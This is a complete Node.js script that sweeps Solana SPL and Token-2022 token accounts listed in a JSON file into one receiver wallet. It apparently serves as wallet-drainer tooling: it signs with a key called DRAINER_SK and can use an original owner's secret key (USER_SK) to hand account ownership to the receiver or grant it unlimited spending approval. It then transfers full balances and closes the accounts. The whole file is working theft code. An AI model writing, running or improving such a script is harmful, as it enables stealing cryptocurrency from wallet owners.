#!/usr/bin/env node
import 'dotenv/config';
import fs from 'node:fs';
import { Connection, Keypair, PublicKey, Transaction, ComputeBudgetProgram } from '@solana/web3.js';
import {
  createAssociatedTokenAccountIdempotentInstruction, createTransferCheckedInstruction,
  createCloseAccountInstruction, createSetAuthorityInstruction, createApproveCheckedInstruction,
  getAssociatedTokenAddress, getMint, getTransferFeeConfig, addExtraAccountMetasForExecute,
  AuthorityType, TOKEN_PROGRAM_ID, TOKEN_2022_PROGRAM_ID,
} from '@solana/spl-token';
import bs58 from 'bs58';

/* ---------- args ---------- */
const args = process.argv.slice(2);
const FLAGS = new Set(['--dry', '--json', '--no-close']);
const VALUED = new Set(['--limit', '--force']);
const opts = { dry: false, json: false, close: true, limit: Infinity, force: null, file: 'accounts.json' };

const die = m => { console.error('\x1b[31m' + m + '\x1b[0m'); process.exit(1); };

for (let i = 0; i < args.length; i++) {
  const a = args[i];
  if (FLAGS.has(a)) {
    if (a === '--dry') opts.dry = true;
    else if (a === '--json') opts.json = true;
    else opts.close = false;
  } else if (VALUED.has(a)) {
    const v = args[++i];
    if (v === undefined) die('missing value for ' + a);
    if (a === '--limit') {
      const n = Number(v);
      if (!Number.isInteger(n) || n < 1) die('--limit needs a positive integer');
      opts.limit = n;
    } else opts.force = v;
  } else if (a.startsWith('--')) die('unknown flag ' + a);
  else opts.file = a;
}

if (opts.force && !['transfer', 'approve', 'setauth', 'close'].includes(opts.force)) die('bad --force value');

const log = m => { if (!opts.json) console.log(m); };
const short = a => a.slice(0, 4) + '\u2026' + a.slice(-4);
const sleep = ms => new Promise(r => setTimeout(r, ms));

/* ---------- env ---------- */
const RPC_LIST = (process.env.RPC || '').split(',').map(s => s.trim()).filter(Boolean);
const RECEIVER = (process.env.EXPECTED_RECEIVER || '').trim();
const PRIORITY = Number(process.env.PRIORITY ?? 120000);

if (!RPC_LIST.length) die('RPC missing');
if (!process.env.DRAINER_SK) die('DRAINER_SK missing');
if (!RECEIVER) die('EXPECTED_RECEIVER missing');
if (!Number.isFinite(PRIORITY) || PRIORITY <= 0) die('bad PRIORITY');

let KEY;
try { KEY = Keypair.fromSecretKey(bs58.decode(process.env.DRAINER_SK)); } catch { die('DRAINER_SK not base58'); }
const PK = KEY.publicKey.toBase58();
if (RECEIVER !== PK) die('receiver mismatch — env ' + RECEIVER + ' / key ' + PK);

/* approve and setauth need the ORIGINAL owner, not the receiver */
const NEED_USER = opts.force === 'approve' || opts.force === 'setauth';
let USER = null;
if (process.env.USER_SK) {
  try { USER = Keypair.fromSecretKey(bs58.decode(process.env.USER_SK.trim())); }
  catch { die('USER_SK not base58'); }
}
if (NEED_USER && !USER) die('--force ' + opts.force + ' needs USER_SK in .env (the account owner)');

const DEST = new PublicKey(RECEIVER);
const pidOf = t => (t === 'token2022' ? TOKEN_2022_PROGRAM_ID : TOKEN_PROGRAM_ID);
const RENT = 2039280, FEE = 60000, U64_MAX = 18446744073709551615n;

if (!fs.existsSync(opts.file)) {
  log('no ' + opts.file + ' yet — nothing to sweep');
  log('save the accounts you want to finish into ' + opts.file);
  process.exit(0);
}

let conn = null;
for (const url of RPC_LIST) {
  try { const c = new Connection(url, 'confirmed'); await c.getSlot(); conn = c; log('rpc ' + url.split('?')[0]); break; }
  catch { log('rpc dead ' + url.split('?')[0]); }
}
if (!conn) die('no live rpc');

let raw;
try { raw = JSON.parse(fs.readFileSync(opts.file, 'utf8')); } catch (e) { die('bad json: ' + e.message); }
if (!Array.isArray(raw) || !raw.length) die('empty accounts list');

const items = raw.map((a, i) => {
  const addr = a.acct || a.address;
  if (!addr) die('item ' + i + ': missing acct');
  if (!a.mint) die('item ' + i + ': missing mint');
  let acct, mint;
  try { acct = new PublicKey(addr); } catch { die('item ' + i + ': bad acct ' + addr); }
  try { mint = new PublicKey(a.mint); } catch { die('item ' + i + ': bad mint ' + a.mint); }
  return { addr: acct, mint, tag: a.prog === 'token2022' ? 'token2022' : 'token',
           decimals: null, amount: null, dest: null, status: 'pending', sig: null, note: null };
});

const work = items.slice(0, opts.limit);
log(work.length + ' item(s)' + (opts.limit < items.length ? ' of ' + items.length : '') + (opts.dry ? ' — DRY' : ''));

const bal = await conn.getBalance(DEST);
const need = new Set(work.map(t => t.mint.toBase58())).size * RENT + work.length * FEE * (opts.close ? 2 : 1);
if (bal < need) log('\x1b[33mwarn: receiver holds ' + (bal / 1e9).toFixed(4) + ' SOL, ~' + (need / 1e9).toFixed(4) + ' needed\x1b[0m');

/* ---------- verify ---------- */
async function verify(t, method) {
  const auth = method === 'approve' || method === 'setauth' ? USER : KEY;
  const acc = (await conn.getParsedAccountInfo(t.addr)).value;
  if (!acc) return 'closed';
  if (!acc.owner.equals(pidOf(t.tag))) return 'wrong token program';
  const p = acc.data?.parsed?.info;
  if (!p) return 'unparseable';
  if (p.mint !== t.mint.toBase58()) return 'mint mismatch';
  if (p.state === 'frozen') return 'frozen';
  if (p.owner !== auth.publicKey.toBase58()) return 'owner is ' + short(p.owner) + ', need ' + short(auth.publicKey.toBase58());
  t.amount = BigInt(p.tokenAmount.amount);
  t.decimals = p.tokenAmount.decimals;
  if (method === 'close') return t.amount === 0n ? null : 'balance not zero';
  if (t.amount === 0n) return 'empty';
  return null;
}

/* ---------- build ---------- */
function base(t) {
  return new Transaction()
    .add(ComputeBudgetProgram.setComputeUnitLimit({ units: t.tag === 'token2022' ? 250000 : 140000 }))
    .add(ComputeBudgetProgram.setComputeUnitPrice({ microLamports: PRIORITY }));
}

async function build(t, method) {
  const pid = pidOf(t.tag);
  const auth = method === 'approve' || method === 'setauth' ? USER : KEY;
  const tx = base(t);

  if (method === 'setauth') {
    tx.add(createSetAuthorityInstruction(t.addr, auth.publicKey, AuthorityType.AccountOwner, DEST, [], pid));
  } else if (method === 'approve') {
    tx.add(createApproveCheckedInstruction(t.addr, t.mint, DEST, auth.publicKey, U64_MAX, t.decimals, [], pid));
  } else if (method === 'close') {
    tx.add(createCloseAccountInstruction(t.addr, DEST, auth.publicKey, [], pid));
  } else {
    t.dest ??= await getAssociatedTokenAddress(t.mint, DEST, true, pid);
    tx.add(createAssociatedTokenAccountIdempotentInstruction(KEY.publicKey, t.dest, DEST, t.mint, pid));
    const x = createTransferCheckedInstruction(t.addr, t.mint, t.dest, auth.publicKey, t.amount, t.decimals, [], pid);
    if (t.tag === 'token2022') {
      try { await addExtraAccountMetasForExecute(conn, x, pid, t.addr, t.mint, t.dest, auth.publicKey, t.amount); }
      catch (e) { t.note = 'hook: ' + e.message; }
    }
    tx.add(x);
  }

  tx.feePayer = KEY.publicKey;
  return { tx, signers: auth === KEY ? [KEY] : [KEY, auth] };
}

async function send(tx, signers) {
  const { blockhash, lastValidBlockHeight } = await conn.getLatestBlockhash('confirmed');
  tx.recentBlockhash = blockhash;
  tx.lastValidBlockHeight = lastValidBlockHeight;

  const sim = await conn.simulateTransaction(tx);
  if (sim.value.err) {
    throw new Error('sim ' + JSON.stringify(sim.value.err) + ' :: ' + (sim.value.logs || []).slice(-3).join(' | '));
  }
  if (opts.dry) return 'dry';

  tx.sign(...signers);
  const sig = await conn.sendRawTransaction(tx.serialize(), { maxRetries: 3 });
  await conn.confirmTransaction({ signature: sig, blockhash, lastValidBlockHeight }, 'confirmed');
  return sig;
}

async function attempt(t, method) {
  let last;
  for (let i = 1; i <= 2; i++) {
    try { const { tx, signers } = await build(t, method); return await send(tx, signers); }
    catch (e) { last = e; if (i === 1) await sleep(1200); }
  }
  throw last;
}

/* ---------- run ---------- */
for (const method of (opts.force ? [opts.force] : ['transfer'])) {
  for (const t of work) {
    let why;
    try { why = await verify(t, method); } catch (e) { why = 'rpc: ' + e.message; }
    if (why) { t.status = 'skip'; t.note = why; log('  skip ' + short(t.addr.toBase58()) + ' — ' + why); continue; }

    if (t.tag === 'token2022' && method === 'transfer') {
      try {
        if (getTransferFeeConfig(await getMint(conn, t.mint, 'confirmed', TOKEN_2022_PROGRAM_ID))) {
          log('  note: ' + short(t.mint.toBase58()) + ' has a transfer fee');
        }
      } catch {}
    }

    try {
      const sig = await attempt(t, method);
      t.status = opts.dry ? 'sim-ok' : 'ok';
      t.sig = sig === 'dry' ? null : sig;
      log('  ' + method + ' ok ' + short(t.addr.toBase58()) + ' ' + (t.sig ? t.sig.slice(0, 10) : '(dry)'));

      if (method === 'transfer' && opts.close) {
        try {
          const csig = await attempt(t, 'close');
          t.note = 'closed';
          if (csig !== 'dry') log('  close ok ' + short(t.addr.toBase58()) + ' ' + csig.slice(0, 10));
        } catch (e) {
          t.note = 'close failed: ' + e.message;
          log('  close skipped ' + short(t.addr.toBase58()) + ' — ' + e.message);
        }
      }
    } catch (e) {
      t.status = 'fail';
      t.note = e.message;
      log('  ' + method + ' FAIL ' + short(t.addr.toBase58()) + ' — ' + e.message);
    }
  }
}

const tally = work.reduce((m, t) => ((m[t.status] = (m[t.status] || 0) + 1), m), {});
if (opts.json) {
  console.log(JSON.stringify({
    tally,
    results: work.map(t => ({ acct: t.addr.toBase58(), mint: t.mint.toBase58(), status: t.status, sig: t.sig, note: t.note })),
  }, null, 2));
} else {
  log('\n' + Object.entries(tally).map(([k, v]) => k + '=' + v).join('  '));
}

process.exit(tally.fail ? 1 : 0);
